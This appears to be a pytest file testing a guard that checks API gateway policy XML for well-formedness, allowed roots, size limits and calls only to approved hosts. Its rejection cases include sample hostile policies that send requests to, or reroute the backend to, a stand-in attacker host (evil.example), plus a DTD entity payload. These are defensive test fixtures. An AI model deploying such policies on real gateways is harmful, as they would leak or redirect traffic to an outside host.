"""Guardrails for hand-written policy XML: well-formed, known root, no calls to unapproved hosts."""

import pytest

from admin_ui.policy_guard import PolicyRejected, check_policy

APPROVED = ["http://10.20.0.250", "http://10.20.0.251", "https://oai-aiplat-dev-eus.openai.azure.com"]
FRAGMENTS = {"aiplat-edge-event"}
OK = (
    '<policies><inbound><base /><rate-limit calls="10" renewal-period="60" /></inbound>'
    "<backend><base /></backend><outbound><base /></outbound><on-error><base /></on-error></policies>"
)


def check(xml: str, root: str = "policies") -> None:
    check_policy(xml, root=root, approved=APPROVED, fragments=FRAGMENTS)


def test_a_plain_policy_passes() -> None:
    check(OK)


@pytest.mark.parametrize(
    ("xml", "reason"),
    [
        ("<policies><inbound>", "well-formed"),
        ("<fragment />", "root"),
        ('<!DOCTYPE x [<!ENTITY e "x">]><policies />', "DTD"),
        ("<policies>" + "<!-- x -->" * 9000 + "</policies>", "64 KB"),
        (
            '<policies><inbound><send-request mode="new" response-variable-name="r"><set-url>https://evil.example/x</set-url></send-request></inbound></policies>',
            "evil.example",
        ),
        (
            '<policies><inbound><send-one-way-request><set-url>@("https://x")</set-url></send-one-way-request></inbound></policies>',
            "expression",
        ),
        (
            '<policies><inbound><set-backend-service base-url="https://evil.example" /></inbound></policies>',
            "evil.example",
        ),
        ('<policies><inbound><include-fragment fragment-id="missing" /></inbound></policies>', "missing"),
    ],
)
def test_unsafe_or_broken_policies_are_refused(xml: str, reason: str) -> None:
    with pytest.raises(PolicyRejected, match=reason):
        check(xml)


def test_calls_to_approved_hosts_and_backends_by_id_are_allowed() -> None:
    check(
        '<policies><inbound><send-request mode="new" response-variable-name="r">'
        "<set-url>http://10.20.0.251/health</set-url></send-request>"
        '<set-backend-service backend-id="openai" />'
        '<include-fragment fragment-id="aiplat-edge-event" /></inbound></policies>'
    )


def test_fragments_have_their_own_root() -> None:
    check(
        '<fragment><set-header name="x-a" exists-action="override"><value>1</value></set-header></fragment>',
        root="fragment",
    )


def test_the_platforms_own_policies_pass() -> None:
    from admin_ui.config import PlatformConfig
    from admin_ui.inputs import TfInputs
    from admin_ui.render import edge_fragment, llm_policy, mcp_policy
    from tests.factories import platform_dict, reconciler_dict

    tf = TfInputs.model_validate({**reconciler_dict(), "deployments": ["gpt-5-mini"]})
    platform = PlatformConfig.model_validate(platform_dict())
    client = "00000000-0000-0000-0000-0000000000c1"
    check(mcp_policy(tf, platform, "echo", platform_api_client_id=client, group_ids=["g1"]))
    check(llm_policy(tf, platform, platform_api_client_id=client, grants=";"))
    check(edge_fragment(tf, platform), root="fragment")
